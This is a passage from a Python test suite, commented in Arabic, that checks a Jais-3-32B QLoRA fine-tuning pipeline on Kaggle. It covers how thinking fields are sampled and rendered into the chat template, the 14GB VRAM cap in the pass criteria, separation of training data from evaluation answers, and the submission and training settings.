    ok = ok and len(s1) == 50 and empty_n == 10 and think_n == 40  # السقف مستوفى
    ok = ok and empty_n / 50 <= 0.2
    ok = ok and sorted(r["id"] for r in s1) == [r["id"] for r in s1]  # ترتيب بالمعرف
    # (ب) حافة «ذوو التفكير أقل من المطلوب»: 2 بتفكير + 10 بلا؛ عينة 10
    # بسقف 20% → 2 ذوي تفكير + 8 فارغين (تجاوز اضطراري موثق لا إخفاق صامت)
    few = ([{"id": f"T{i:02d}", "messages": [{"role": "assistant", "content": "ج", "think": "تفكير"}]} for i in range(2)]
           + [{"id": f"E{i:02d}", "messages": [{"role": "assistant", "content": "ج"}]} for i in range(10)])
    f1 = mlib.think_capped_sample(few, 10, 0.2)
    f_empty = sum(1 for r in f1 if not mlib.record_has_real_thinking(r))
    ok = ok and len(f1) == 10 and f_empty == 8
    # (ج) حافة «صفر ذوي تفكير»: عينة منتظمة من الفارغين وحدهم (توافق النمط القديم)
    all_empty = [{"id": f"X{i:02d}", "messages": [{"role": "assistant", "content": "ج"}]} for i in range(10)]
    a1 = mlib.think_capped_sample(all_empty, 5, 0.2)
    ok = ok and len(a1) == 5 and a1 == mlib.think_capped_sample(all_empty, 5, 0.2)
    # (د) حافة «n ≥ المجموعة»: تُعاد المجموعة كاملة بلا تغيير
    ok = ok and [r["id"] for r in mlib.think_capped_sample(recs, 100, 0.2)] == \
        sorted(r["id"] for r in recs)
    # (هـ) البيانات الملتزمة v0.3 فعليًا: 5562 سجلًا → عينة 2000 بسقف 20%
    import glob as _glob
    ds_dir = os.path.join(ROOT, "datasets", "v0.3")
    records = []
    for f in sorted(_glob.glob(os.path.join(ds_dir, "sft-*.jsonl"))):
        for line in open(f, encoding="utf-8"):
            if line.strip():
                records.append(json.loads(line))
    v1 = mlib.think_capped_sample(records, 2000, 0.2)
    v2 = mlib.think_capped_sample(records, 2000, 0.2)
    v_empty = sum(1 for r in v1 if not mlib.record_has_real_thinking(r))
    ok = ok and len(records) == 5562 and len(v1) == 2000
    ok = ok and v_empty == 400 and v_empty / 2000 <= 0.2     # 20.0% بعد 47.9%
    ok = ok and [r["id"] for r in v1] == [r["id"] for r in v2]  # حتمية بايت-ببايت
    # بلا مساس للسجلات نفسها (نفس كائنات المجموعة — لا نسخ ولا تعديل) وبلا
    # تداخل مع معرفات البطارية/المجسات (الفصل الصارم قائم على المجموعة كلها)
    ids = {id(r) for r in records}
    ok = ok and all(id(r) in ids for r in v1)
    prot_texts, prot_ids = mlib.protected_texts(BATTERY, PROBES)
    ok = ok and not [r for r in v1 if str(r.get("id", "")) in prot_ids]
    check("M3C-T31 (دفعة 45) سقك السجلات الفارغة التفكير ≤20% في عينة التدريب: "
          "الدالة الصرفة حتمية بايت-ببايت ومستوفية للسقف على بيانات اصطناعية "
          "(10/50 فارغًا) وترتيبها بالمعرف · الحواف الموثقة سلوكيًا (ذوو "
          "التفكير الأقل من المطلوب: 8/10 اضطرارًا لا إخفاقًا · صفر ذوي تفكير: "
          "توافق النمط القديم · n≥المجموعة: إعادة كاملة) · بيانات v0.3 "
          "الملتزمة: 400/2000 فارغًا = 20.0% بعد أن كانت 958/2000 = 47.9% "
          "بالجولة 3 — نفس كائنات المجموعة بلا أي مساس (بصمات MANIFEST "
          "باقية) وصفر تداخل مع معرفات البطارية/المجسات", bool(ok))


def t32_think_fields_reach_template_fix():
    """M3C-T32 — (دفعة 47 — أمر المالك: عالج إغلاق التفكير الفوري من جذوره:
    افحص مصدر بيانات التفكير وطريقة إعدادها والقالب المستخدم أثناء التدريب)
    العلة الجذرية المكتشفة من كود النواة وأدلة الجولة 4: tokenize_record كان
    يعيد بناء الرسائل بحقلَي role/content حصرًا فيُسقط حقل التفكير من كل
    السجلات قبل قالب Jais الإلزامي، فيُرفض ثم يُعاد بحقن think="" للجميع —
    100% من عينة التدريب تتدرب على الإغلاق الفوري مهما كان سقك السجلات
    الفارغة (سقك 20% بالجولة 4 لم يكن له أي أثر: immediate_closure البعدي
    22/22 ووسيط الخام 3383→216).
    الفحص سلوكي بمحاكي قالب يطبق عقد قالب Jais الحرفي (رفض رسالة مساعد بلا
    حقل تفكير · رسم `<ifm|think>\n{تفكير}</ifm|think>` للسجل ذي التفكير ·
    رسم `<ifm|think>\n</ifm|think>` للفارغ) + إثبات أن النمط القديم كان
    سيقتل التفكير كله (إعادة بناء بلا حقول تفكير → رفض القالب → حقن think=""
    لسجل ذي تفكير حقيقي) وأن النمط الجديد يحمل التفكير حرفيًا."""
    import m3_canary_jais32b as kernel
    import m3_canary_lib as mlib
    from m2_run_battery import ensure_thinking_fields

    class JaisLikeTemplate:
        """محاكي عقد قالب Jais: نفس العلامة النصية للرفض ونفس رسم التفكير."""
        def apply_chat_template(self, msgs, tokenize=True,
                                 add_generation_prompt=False):
            out = []
            for m in msgs:
                if m.get("role") == "assistant":
                    if not any(k in m for k in (
                            "think", "reasoning", "reasoning_content",
                            "think_fast", "think_faster")):
                        raise Exception(
                            "Assistant message is missing a thinking field. "
                            "Provide one of: think, reasoning, reasoning_content, "
                            "think_fast, think_faster.")
                    think = str(m.get("think", "") or "")
                    if think:
                        rendered = '<ifm|think>\n' + think + '</ifm|think>' + m["content"]
                    else:
                        rendered = '<ifm|think>\n</ifm|think>' + m["content"]
                    out.append('<|ifm|im_start|>assistant\n' + rendered + '<|ifm|im_end|>')
                else:
                    out.append('<|ifm|im_start|>' + m.get("role", "user") + '\n'
                               + str(m.get("content", "")) + '<|ifm|im_end|>')
            return out

    tok = JaisLikeTemplate()
    ok = True
    real = {"role": "assistant", "content": "الجواب النهائي",
            "think": "تفكير حقيقي خطوة بخطوة"}
    # (أ) النمط القديم (إعادة بناء بلا حقول تفكير) كان يقتل التفكير كله:
    # القالب يرفض ثم يُحقن think="" لكل المساعدين حتى ذوي التفكير الحقيقي
    old_msgs = [{"role": t["role"], "content": t["content"]} for t in (real,)]
    try:
        tok.apply_chat_template(old_msgs)
        ok = False   # القالب الحقيقي يرفض — عدم الرفض يعني فساد المحاكي
    except Exception as e:
        ok = ok and "missing a thinking field" in str(e)
    injected = ensure_thinking_fields(old_msgs)
    rendered_old = tok.apply_chat_template(injected)
    ok = ok and rendered_old[0].startswith(
        "<|ifm|im_start|>assistant\n<ifm|think>\n</ifm|think>")   # إغلاق فوري
    # (ب) النمط الجديد (carry_thinking_fields) يحمل التفكير حرفيًا
    carried = kernel.carry_thinking_fields(real)
    ok = ok and carried.get("think") == "تفكير حقيقي خطوة بخطوة"
    rendered_new = tok.apply_chat_template([carried])
    ok = ok and "تفكير حقيقي خطوة بخطوة" in rendered_new[0] \
        and "<ifm|think>\nتفكير حقيقي خطوة بخطوة</ifm|think>" in rendered_new[0]
    # والسجل الفارغ وحده يُحقن think="" (سلوك القالب القياسي)
    empty = kernel.carry_thinking_fields(
        {"role": "assistant", "content": "جواب بلا تفكير"})
    ok = ok and "think" not in empty
    rendered_empty = tok.apply_chat_template(ensure_thinking_fields([empty]))
    ok = ok and rendered_empty[0].startswith(
        "<|ifm|im_start|>assistant\n<ifm|think>\n</ifm|think>")
    # (ج) الحقول الخمسة كلها تُنقل كما هي (لا think وحده) والقيم الفارغة لا
    # تُنقل كأنها حقيقية
    five = kernel.carry_thinking_fields(
        {"role": "assistant", "content": "x", "reasoning": "منطق",
         "think": "", "think_fast": None})
    ok = ok and five.get("reasoning") == "منطق" and five["think"] == "" \
        and "think_fast" not in five
    # (د) السلوك الكامل عبر مسار النواة نفسه: زوج (كامل/موجّه) عبر
    # apply_chat_template_pair مع المحاكي — السجل ذو التفكير يُرسم بتفكيره
    rec = {"id": "R1", "messages": [
        {"role": "user", "content": "سؤال"}, real]}
    msgs = [{"role": "system", "content": "نظام"}] + \
        [kernel.carry_thinking_fields(t) for t in rec["messages"]]
    prompt_msgs = [{"role": "system", "content": "نظام"}] + \
        [kernel.carry_thinking_fields(t) for t in rec["messages"][:-1]]
    full, prompt = mlib.apply_chat_template_pair(
        tok, msgs, prompt_msgs, ensure_thinking_fields, lambda x: x)
    ok = ok and "تفكير حقيقي خطوة بخطوة" in "".join(str(x) for x in full)
    # (هـ) النواة تحمل المسبار الفاشل-المغلق + إحصاءات التفكير المُرسم
    k = read(KERNEL)
    ok = ok and "tokenized_think_stats" in k and "render_probe" in k
    ok = ok and "think_found_in_render" in k and "مسبار إثبات التفكير" in k
    ok = ok and "records_rendered_empty_think" in k
    check("M3C-T32 (دفعة 47) حقول التفكير تصل قالب التدريب: النمط القديم كان "
          "يسقطها فيُحقن think=\"\" للجميع (برهان سلوكي بمحاكي عقد قالب Jais: "
          "سجل ذو تفكير حقيقي رُسم بإغلاق فوري) — وcarry_thinking_fields الجديدة "
          "تحمل الحقول الخمسة حرفيًا فيُرسم التفكير الحقيقي بالخسارة والفارغ "
          "وحده يُغلق — ومسبار الإثبات الفاشل-المغلق وإحصاءات التفكير المُرسم "
          "في دليل التوكنة يمنعان عودة العلة خفيةً", bool(ok))


def t33_training_pass_vram_pillar_fix():
    """M3C-T33 — (دفعة 47 — أمر المالك: صحّح التعارض بين training_pass وحد
    ذاكرة GPU: يجب أن تعكس نتيجة النجاح جميع معايير التشغيل بما فيها حد 14GB)
    الجولة 4 وثّقت فشل معيار A (ذروة 14.25GB على GPU1 > سقف 14.0) بينما حملت
    training_pass=true بأركان C1-C6 الستة التي لم تُدخل السقف — تعارض صريح.
    الإصلاح: C7_vram_within_14gb عمودًا ملزمًا في training_pass_checks نفسها.
    الفحص ساكن + حسابي على دليل الجولة 4 الملتزم نفسه (بلا تعديله): بإضافة
    C7 يصبح حكم الجولة 4 false — إيضاح موثق لا مساس بالأدلة المجمدة."""
    k = read(KERNEL)
    ok = "C7_vram_within_14gb" in k \
        and '"C7_vram_within_14gb": bool(' in k \
        and 'criteria.get("A_vram_peak_per_gpu_within_14gb")' in k
    # training_pass = كل الأركان — وC7 داخل القاموس قبل all()
    m = re.search(r"training_checks = \{(.*?)\n    \}\n    training_pass = all\(training_checks.values\(\)\)", k, re.S)
    ok = ok and m is not None and "C7_vram_within_14gb" in (m.group(1) if m else "")
    # حسابيًا من دليل الجولة 4 الملتزم (الملف مجمد — يُقرأ ولا يُمس):
    ev = json.load(open(os.path.join(RES_M3, "train-jais-32b-qlora-r8-t4x2-v4.json"),
                       encoding="utf-8"))
    crit_a = (ev.get("criteria") or {}).get("A_vram_peak_per_gpu_within_14gb") or {}
    ok = ok and crit_a.get("pass") is False \
        and crit_a.get("measured") == [11.1103515625, 14.2548828125] \
        and crit_a.get("cap") == 14.0
    # وبإعادة الحساب بالأركان السبعة: حكم الجولة 4 كان سيكون false —
    # الإيضاح الموثق (بلا تعديل الدليل المجمد)
    old_checks = ev.get("training_pass_checks") or {}
    ok = ok and set(old_checks) == {"C1_min_steps", "C2_loss_declined",
                                    "C3_zero_nonfinite", "C4_zero_oom",
                                    "C5_adapter_saved_verified", "C6_resume_proven"}
    ok = ok and all(old_checks.values()) and ev.get("training_pass") is True
    new_pass = all(old_checks.values()) and bool(crit_a.get("pass"))
    ok = ok and new_pass is False   # بالسقف المُلزم: الجولة 4 تُرفض ميكانيكيًا أيضًا
    # والنص الموجه للمشغل يذكر الأركان السبعة
    ok = ok and "أركان training_pass السبعة" in k
    check("M3C-T33 (دفعة 47) سقف VRAM ‏14GB عمودًا ملزمًا في training_pass: "
          "C7_vram_within_14gb داخل training_checks قبل all() يقرأ معيار A "
          "نفسه — ودليل الجولة 4 الملتزم يثبت التعارض المصحح (فشل A بذروة "
          "14.25GB > سقف 14.0 مع training_pass=true بالأركان الستة القديمة "
          "— وبالأركان السبعة يصبح الحكم false: الجولة كانت ستُرفض ميكانيكيًا "
          "أيضًا لا جودةً فقط) — بلا أي خفض لمعيار ولا مساس للأدلة المجمدة", bool(ok))


def t34_protected_texts_cover_expected_answers():
    """M3C-T34 — (دفعة 48: ثغرة enforcement بالفصل الصارم مكتشفة ومُصلحة —
    حقل expected بالبطارية يحمل الجانب المساعد وكانت protected_texts تجمع
    task/turns/messages حصرًا؛ الإصلاح جمع expected داخلها — رفع حماية لا خفض
    بوابة. دفعة 49 — أمر المالك: تقوية الفحص ليغطي جميع الأجوبة المرجعية
    الـ162 واحدة-واحدة لا عينة واحدة فقط) الفحص الدائم الموسع يمنع عودة
    الثغرة بأي شكل: (أ) كل جواب متوقع من الـ162 يجب أن يكون عضوًا حرفيًا في
    المجموعة المحمية — عضوية كل واحد لا عينة، (ب) التسريب الاصطناعي لكل
    جواب من الـ162 كرسالة مساعد في سجل تدريبي يجب أن يُكشف واحدًا-واحدًا —
    كشف كامل لا عينة، (ج) بيانات المستودع الفعلية كلها (v0.1 حتى
    v0.4-grounded) صفر انتهاكات بالحماية الموسعة، (د) الكود يجمع expected
    فعليًا (المصدر الواحد للحقيقة) — لا يُقبل الفصل بالادعاء ولا بعينة."""
    import m3_canary_lib as mlib
    texts, ids = mlib.protected_texts(BATTERY, PROBES)
    # (أ) كل الأجوبة المرجعية الـ162 مجموعة من البطارية وعضويتها كاملة في
    #     المجموعة المحمية تُفحص واحدة-واحدة (لا عينة واحدة ولا عدّ أسمي)
    import json as _json
    expected_answers = []          # [(case_id, الجواب المتوقع المقلّم)]
    n_expected = 0
    for line in open(BATTERY, encoding="utf-8"):
        if not line.strip():
            continue
        row = _json.loads(line)
        e = row.get("expected")
        if isinstance(e, str) and e.strip():
            n_expected += 1
            expected_answers.append((str(row.get("id")), e.strip()))
    missing_membership = [(cid, txt[:40]) for cid, txt in expected_answers
                          if txt not in texts]
    ok = n_expected == 162 and len(expected_answers) == 162 \
        and not missing_membership and {cid for cid, _ in expected_answers} \
        == {f"EVAL-v0-{i:03d}" for i in range(1, 163)}
    if missing_membership:
        print(f"  أجوبة متوقعة خارج الحماية ({len(missing_membership)}): "
              f"{missing_membership[:3]}")
    # (ب) إثبات إغلاق الثغرة سلوكيًا لكل جواب من الـ162: سجل تدريبي محتواه
    #     جواب مرجعي متوقع حرفيًا (النمط القديم كان يمرره) — كل جواب يُحقن
    #     بسجل مستقل ويجب أن يُكشف (162/162 كشفًا — عينة واحدة لا تكفي)
    leaks = [{"id": f"SFT-LEAK-EXPECTED-{i:03d}",
              "messages": [{"role": "assistant", "content": txt}]}
             for i, (cid, txt) in enumerate(expected_answers, start=1)]
    viol = mlib.exclusion_violations(leaks, texts, ids)
    undetected = [leaks[i]["id"] for i in range(len(leaks))
                  if not any(v.get("id") == leaks[i]["id"] for v in viol)]
    ok = ok and len(leaks) == 162 and not undetected \
        and all(v.get("reason") == "نص رسالة يطابق نصًا محميًا حرفيًا" for v in viol)
    if undetected:
        print(f"  تسريبات متوقعة لم تُكشف ({len(undetected)}): {undetected[:3]}")
    # (ج) بيانات المستودع الفعلية كلها: صفر انتهاكات بالحماية الموسعة
    for ver in ("v0.1", "v0.2", "v0.3", "v0.4-grounded"):
        real = []
        d = os.path.join(ROOT, "datasets", ver)
        if not os.path.isdir(d):
            continue
        for f in sorted(os.listdir(d)):
            if f.endswith(".jsonl"):
                for line in open(os.path.join(d, f), encoding="utf-8"):
                    if line.strip():
                        real.append(_json.loads(line))
        v = mlib.exclusion_violations(real, texts, ids)
        if v:
            ok = False
            print(f"  انتهاك فصل في {ver}: {v[:3]}")
    # (د) الكود يجمع expected فعليًا (المصدر الواحد للحقيقة — لا مصدرين)
    lib_src = open(os.path.join(SCRIPTS, "kaggle", "m3_canary_lib.py"),
                   encoding="utf-8").read()
    ok = ok and 'expected = row.get("expected")' in lib_src
    check("M3C-T34 (دفعة 48 + تقوية دفعة 49) الفصل الصارم يغطي جميع أجوبة "
          "البطارية المتوقعة واحدًا-واحدًا: حقل expected (162 جوابًا مرجعيًا "
          "كاملة من EVAL-v0-001 حتى EVAL-v0-162) داخل protected_texts "
          "بعضوية كاملة 162/162 لا عينة — والتسريب الاصطناعي لكل جواب منها "
          "كسجل تدريبي يُكشف 162/162 (النمط القديم كان يمررها كلها) — وبيانات "
          "المستودع الفعلية كلها (v0.1/v0.2/v0.3/v0.4-grounded) صفر انتهاكات "
          "بالحماية الموسعة — رفع الحماية لا خفض أي معيار", bool(ok))



def t35_vram_c7_fix():
    """M3C-T35 — (دفعة 51 — أمر المالك: عالج ذروة VRAM التي تجاوزت سقف 14GB)
    إصلاح C7 المُسبب لرفض الجولة 5 ميكانيكيًا (GPU1 = 14.4834GB > 14.0)،
    بالمقاربة المقيسة فعليًا على Kaggle (تشغيل B51 الأول): expandable_segments
    تُضبط قبل استيراد torch في أبناء التدريب حصرًا — تقلص تجزئة المخصص الكاش
    (أثر مقيس: ذروة 14.48 → 13.19GB = −1.29GB بنفس توازن auto وبيانات
    v0.5 · 8 خطوات · صفر OOM) — مع توثيق الخطة المقيسة في الدليل (vram_plan)
    ومنع عودة الميزانية الصريحة المرفوضة (فشل تحميلها: مجموع 19GiB دون
    احتياج النموذج). أسوأ الحالة (أطول السجلات) يقيسه مسبار auto-longmax
    في نواة B51 قبل أي جولة سادسة."""
    k = read(KERNEL)
    ok = 'PYTORCH_CUDA_ALLOC_CONF' in k
    # الترتيب الملزم: setdefault قبل import torch داخل حارس الأبناء
    i_guard = k.find('if PHASE != "all":')
    i_conf = k.find('    configure_training_allocator()', i_guard)
    i_torch = k.find("    import torch  # noqa: E402")
    ok = ok and -1 < i_guard < i_conf < i_torch
    ok = ok and 'os.environ.setdefault("PYTORCH_CUDA_ALLOC_CONF"' in k
    # الخطة المقيسة موثقة في الدليل
    ok = ok and '"placement": "auto + expandable_segments"' in k
    ok = ok and "11.07/13.19GB" in k
    # الميزانية الصريحة المرفوضة بعد القياس لا تعود
    ok = ok and "TRAIN_MAX_MEMORY_GIB" not in k
    check("M3C-T35 إصلاح C7 (دفعة 51 — مقيسًا): expandable_segments قبل "
          "استيراد torch في أبناء التدريب (أثر مقيس على Kaggle: ذروة GPU1 "
          "14.48 → 13.19GB بنفس auto وبيانات v0.5 · صفر OOM) + الخطة "
          "موثقة في الدليل (vram_plan بالأرقام) + الميزانية الصريحة "
          "{0:10.25, 1:8.75} رُفضت بعد القياس (فشل تحميل: 19GiB دون "
          "احتياج النموذج) — وأسوأ الحالة يقيسه مسبار auto-longmax بنواة "
          "B51 قبل أي جولة سادسة", bool(ok))



def _load_kernel_for_behavior():
    """استيراد النواة بطور all — لا torch ولا شبكة ولا GPU ولا تنفيذ تدريب."""
    import importlib.util
    spec = importlib.util.spec_from_file_location("m3c_kernel_behavior", KERNEL)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def t36_allocator_behavior():
    """قيمة expandable_segments وتوقيتها سلوكيًا لا بمجرد وجود اسم المتغير."""
    km = _load_kernel_for_behavior()
    key = "PYTORCH_CUDA_ALLOC_CONF"
    previous = os.environ.get(key)
    ok = True
    try:
        os.environ.pop(key, None)
        ok = km.configure_training_allocator() == "expandable_segments:True"
        os.environ[key] = "backend:cublas"
        ok = ok and km.configure_training_allocator() == "backend:cublas"
    finally:
        if previous is None:
            os.environ.pop(key, None)
        else:
            os.environ[key] = previous
    source = read(KERNEL)
    guard = source.find('if PHASE != "all":')
    call = source.find("    configure_training_allocator()", guard)
    torch_import = source.find("    import torch  # noqa: E402", guard)
    ok = ok and -1 < guard < call < torch_import
    ok = ok and 'os.environ.setdefault("PYTORCH_CUDA_ALLOC_CONF", "expandable_segments:True")' in source
    check("M3C-T36 سلوك مخصص الذاكرة: الدالة الحقيقية تضبط expandable_segments:True "
          "قبل torch وتحافظ على قيمة صريحة للمشغل — والنداء داخل حارس الأبناء "
          "يسبق الاستيراد (لا يكفي وجود اسم PYTORCH_CUDA_ALLOC_CONF)", ok)


def t37_c7_cap_behavior():
    """السقف الفعلي 14GB في مسار الحكم وفي افتراضات المكتبة والحدود."""
    import inspect
    import m3_canary_lib as mlib
    km = _load_kernel_for_behavior()
    ok = km.C7_VRAM_CAP_GB == 14.0
    ok = ok and inspect.signature(mlib.evaluate_criteria).parameters["vram_cap_gb"].default == 14.0
    ok = ok and inspect.signature(mlib.vram_cap_assessment).parameters["cap_gb"].default == 14.0
    for peak, expected in ((14.0, True), (14.01, False), (14.48, False), (15.0, False)):
        report = mlib.evaluate_criteria(
            [11.0, peak], km.C7_VRAM_CAP_GB, 0, 1.0, 0.5, 0, True)
        actual = report["A_vram_peak_per_gpu_within_14gb"]["pass"]
        if actual is not expected:
            ok = False
            print(f"  حد C7 خاطئ عند {peak}: {actual}")
        report = mlib.vram_cap_assessment([11.0, peak])
        if report["pass"] is not expected:
            ok = False
            print(f"  تقرير C7 خاطئ عند {peak}: {report}")
    source = read(KERNEL)
    ok = ok and source.count("vram_cap_gb=C7_VRAM_CAP_GB") == 1
    ok = ok and "vram_review = mlib.vram_cap_assessment(peak_gb, cap_gb=C7_VRAM_CAP_GB)" in source
    check("M3C-T37 سلوك سقف C7: الثابت الحقيقي 14.0 وافتراضا المكتبة 14.0 "
          "والحكم يرفض 14.01/14.48/15.0 ويقبل 14.0 — والثابت مربوط في مسار "
          "training_pass والتقرير معًا (رفع السقف إلى 15 يفشل الفحص)", ok)


def t38_submission_defaults_behavior():
    """ميتاداتا الدفع الفعلية: T4×2 وبلا resume افتراضي."""
    import m3_canary_push_run as coord
    parser = coord.build_arg_parser()
    base_args = ["--kaggle-user", "testuser", "--download-dir", "/tmp/m3c-unused"]
    default = parser.parse_args(base_args)
    explicit = parser.parse_args(base_args + ["--resume-kernel", "owner/previous"])
    ok = default.resume_kernel is None
    meta = coord.build_kernel_metadata(default, "testuser/m3-canary-jais32b")
    ok = ok and meta["machine_shape"] == "NvidiaTeslaT4"
    ok = ok and meta["kernel_sources"] == [] and meta["enable_gpu"] is True
    ok = ok and meta["enable_tpu"] is False and meta["is_private"] is True
    ok = ok and meta["enable_internet"] is True
    resumed = coord.build_kernel_metadata(explicit, "testuser/m3-canary-jais32b")
    ok = ok and resumed["kernel_sources"] == ["owner/previous"]
    ok = ok and "meta = build_kernel_metadata(args, kernel_ref)" in read(COORD)
    check("M3C-T38 افتراضات إرسال النواة: بدون --resume-kernel تكون "
          "kernel_sources=[] (لا استئناف افتراضي) والآلة NvidiaTeslaT4 "
          "بGPU/إنترنت/خصوصية — والاستئناف الصريح وحده يُرفق — والمسار الفعلي "
          "يستخدم الدالة (P100 أو resume افتراضي يفشل الفحص)", ok)


def t39_clean_base_and_training_contract():
    """حارس الأساس النظيف قبل التحميل وإعدادات التدريب المعتمدة فعلًا."""
    km = _load_kernel_for_behavior()
    ok = km.THERAPEUTIC_CLEAN_BASE is True
    km.find_resume_ckpt = lambda: (None, None)
    km.save_evidence = lambda *a, **k: None
    km.enforce_clean_base()  # النظيف لا يرفض
    km.find_resume_ckpt = lambda: ("/tmp/previous", "test-attached-kernel")
    rejected = False
    try:
        km.enforce_clean_base()
    except RuntimeError:
        rejected = True
    ok = ok and rejected
    km.find_resume_ckpt = lambda: (None, None)
    km.RESUME_DIR = "/tmp/explicit"
    rejected = False
    try:
        km.enforce_clean_base()
    except RuntimeError:
        rejected = True
    ok = ok and rejected
    km.RESUME_DIR = None
    source = read(KERNEL)
    train_start = source.index("def train_child():")
    ok = ok and source.index("enforce_clean_base()", train_start) < \
        source.index("load_model_for_training()", train_start)
    ok = ok and km.DATASET_VERSION == "v0.6-grounded"
    ok = ok and (km.LORA_R, km.LORA_ALPHA, km.LORA_DROPOUT) == (8, 16, 0.05)
    ok = ok and (km.MICRO_BS, km.GRAD_ACCUM) == (1, 8)
    ok = ok and (km.LR, km.WARMUP_STEPS) == (1e-4, 20)
    ok = ok and (km.CTX, km.TARGET_OPT_STEPS) == (1024, 250)
    ok = ok and km.MODEL_REPO == "inception42/Jais-3-32B"
    check("M3C-T39 عقد الجولة: حارس الأساس النظيف يرفض مصدر resume تلقائيًا "
          "وصريحًا وينفذ قبل تحميل النموذج · مزيج v0.6 · Jais-3-32B · "
          "r8/α16/dropout0.05 · micro1/accum8 · LR1e-4/warmup20 · سياق1024 · "
          "250 خطوة — أيا من هذه الطفرات يفشل الفحص", ok)


def main():
    print("== دفعة 32/36: اختبارات التدريب الفعلي والجلسة العلاجية — العدة والدليل (قراءة-فقط) ==")
    tests = (t01_files_exist, t02_guard_profile, t03_kernel_spec_compliance,
              t04_strict_data_separation, t05_lib_pure_functions,
              t06_coordinator_fail_closed, t07_transformers_channel_and_filters,
              t08_no_fabricated_evidence, t09_validator_vacuous_pass_regression,
              t10_no_secrets, t11_template_rejection_fallback,
              t12_run47544601370_failure_chain_fixes,
              t13_gc_fail_closed_guard,
              t14_torch_shadowing_regression,
              t15_gc_api_signature_regression,
              t16_evidence_commit_fail_closed,
              t17_gpu_release_and_feasibility,
              t18_process_separation_contract,
              t19_lora_targets_extraction,
              t20_checkpoint_state_contract,
              t21_time_budget_deadline_math,
              t22_coordinator_time_budget_modes,
              t23_workflow_collect_separation,
              t24_upload_dirs_card_guard,
              t25_therapeutic_session_readiness,
              t26_quality_acceptance_gate,
              t27_coordinator_live_quota_gate,
              t28_collect_only_bypasses_quota_read_and_gate,
              t29_immediate_closure_detector_matches_generation_reality,
              t30_round3_regressions_root_cause,
              t31_think_capped_sample_fix,
              t32_think_fields_reach_template_fix,
              t33_training_pass_vram_pillar_fix,
              t34_protected_texts_cover_expected_answers,
              t35_vram_c7_fix,
              t36_allocator_behavior,
              t37_c7_cap_behavior,
              t38_submission_defaults_behavior,
              t39_clean_base_and_training_contract)
    requested = os.environ.get("ALKEMOS_M3C_TESTS")
    if requested:
        wanted = {name.strip() for name in requested.split(",") if name.strip()}
        tests = tuple(t for t in tests if t.__name__ in wanted)
        if not tests or {t.__name__ for t in tests} != wanted:
            raise SystemExit(f"ALKEMOS_M3C_TESTS يحتوي أسماء غير معروفة: {requested}")
    for t in tests:
        try:
            t()
        except Exception as e:  # فشل الاستثناء = فشل الفحص
            import traceback
            traceback.print_exc()
            FAIL.append(f"{t.__name__}: استثناء {e!r}")
            print(f"[FAIL] {t.__name__} raised {e!r}", flush=True)
    print(f"\n== الخلاصة: {len(PASS)} PASS · {len(FAIL)} FAIL ==")
    sys.exit(1 if FAIL else 0)
if __name__ == "__main__":
    main()
